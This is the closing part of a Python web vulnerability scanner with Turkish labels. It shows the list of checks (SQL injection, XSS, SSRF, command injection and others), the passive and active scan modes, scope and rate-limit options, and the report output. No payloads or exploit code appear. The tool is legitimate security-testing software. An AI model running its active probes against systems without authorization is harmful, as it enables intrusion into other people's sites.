            ("SQL Injection", self.scan_sqli),
            ("XSS", self.scan_xss),
            ("CSRF", self.scan_csrf),
            ("LFI", self.scan_lfi),
            ("SSTI", self.scan_ssti),
            ("Open Redirect", self.scan_open_redirect),
            ("Command Injection", self.scan_command_injection),
            ("XXE", self.scan_xxe),
            ("SSRF + Host Header", self.scan_ssrf),
            ("IDOR + Yetkilendirme", self.scan_idor),
            ("Parametre Fuzzing", self.scan_param_fuzz),
            ("Rate Limiting", self.scan_rate_limiting),
        ]

        if self.scan_type == 'passive':
            scans = passive_scans
        elif self.scan_type == 'xss':
            scans = passive_scans + ([("XSS", self.scan_xss)] if self.active else [])
        elif self.scan_type == 'sqli':
            scans = passive_scans + ([("SQL Injection", self.scan_sqli)] if self.active else [])
        else:
            scans = passive_scans + (active_scans if self.active else [])

        for name, fn in scans:
            try:
                fn()
            except KeyboardInterrupt:
                log('INFO', "Durduruluyor...")
                break
            except Exception as e:
                log('ERROR', f"{name}: {e}")

        elapsed = time.time() - t0
        critical = sum(1 for v in self.vulnerabilities if v['severity'] == 'CRITICAL')
        high = sum(1 for v in self.vulnerabilities if v['severity'] == 'HIGH')
        medium = sum(1 for v in self.vulnerabilities if v['severity'] == 'MEDIUM')
        low = sum(1 for v in self.vulnerabilities if v['severity'] == 'LOW')

        print()
        print(f"{C.BOLD}{'═' * 65}{C.END}")
        log('OK', f"Tarama bitti — {elapsed:.1f}s | {self._req_count} istek")
        print(
            f"  {C.RED + C.BOLD}KRİTİK:{critical}{C.END}  {C.RED}YÜK:{high}{C.END}  {C.YELLOW}ORTA:{medium}{C.END}  {C.BLUE}DÜŞÜK:{low}{C.END}")
        print(f"{C.BOLD}{'═' * 65}{C.END}")


def main():
    p = argparse.ArgumentParser(
        description='WebScan Pro v4.0 — Profesyonel Web Güvenlik Tarayıcı',
        formatter_class=argparse.RawTextHelpFormatter,
    )
    p.add_argument('-u', '--url', required=True)
    p.add_argument('-o', '--output', default='rapor.html')
    p.add_argument('--json', default=None, help='JSON rapor dosyası')
    p.add_argument('--timeout', type=int, default=10)
    p.add_argument('--threads', type=int, default=5)
    p.add_argument('--deep', action='store_true')
    p.add_argument('--active', action='store_true', help='Aktif payload/probe testlerini çalıştır')
    p.add_argument(
        '--scan-type',
        default='full',
        choices=['full', 'xss', 'sqli', 'passive'],
        help='Tarama kapsamı: full | xss | sqli | passive',
    )
    p.add_argument('--verbose', action='store_true')
    p.add_argument('--auth-cookie', default=None, help='Cookie string: "session=abc; token=xyz"')
    p.add_argument('--auth-header', action='append',
                   help='Header: "Authorization: Bearer TOKEN" (tekrarlanabilir)')
    p.add_argument('--scope', default=None, help='İzin verilen domain\'ler: "a.com,b.com"')
    p.add_argument('--exclude', default=None, help='Hariç tutulan yollar: "/logout,/delete"')
    p.add_argument(
        '--rate-limit',
        type=float,
        default=0.0,
        help='Her HTTP isteğinden sonra saniye cinsinden bekleme (0 = kapalı)',
    )
    args = p.parse_args()

    if not args.url.startswith(('http://', 'https://')):
        args.url = 'http://' + args.url

    scope = args.scope.split(',') if args.scope else None
    exclude = args.exclude.split(',') if args.exclude else None

    scanner = WebScanner(
        target_url=args.url,
        timeout=args.timeout,
        threads=args.threads,
        deep=args.deep,
        verbose=args.verbose,
        active=args.active,
        scan_type=args.scan_type,
        auth_cookie=args.auth_cookie,
        auth_headers=args.auth_header,
        rate_limit=args.rate_limit,
        scope_domains=scope,
        exclude_paths=exclude,
    )

    scanner.run()

    html_out = scanner.generate_html_report(args.output)
    log('OK', f"HTML rapor → {html_out}")

    if args.json:
        data = scanner.generate_json_report()
        with open(args.json, 'w', encoding='utf-8') as f:
            json.dump(data, f, ensure_ascii=False, indent=2, default=str)
        log('OK', f"JSON rapor → {args.json}")


if __name__ == '__main__':
    main()

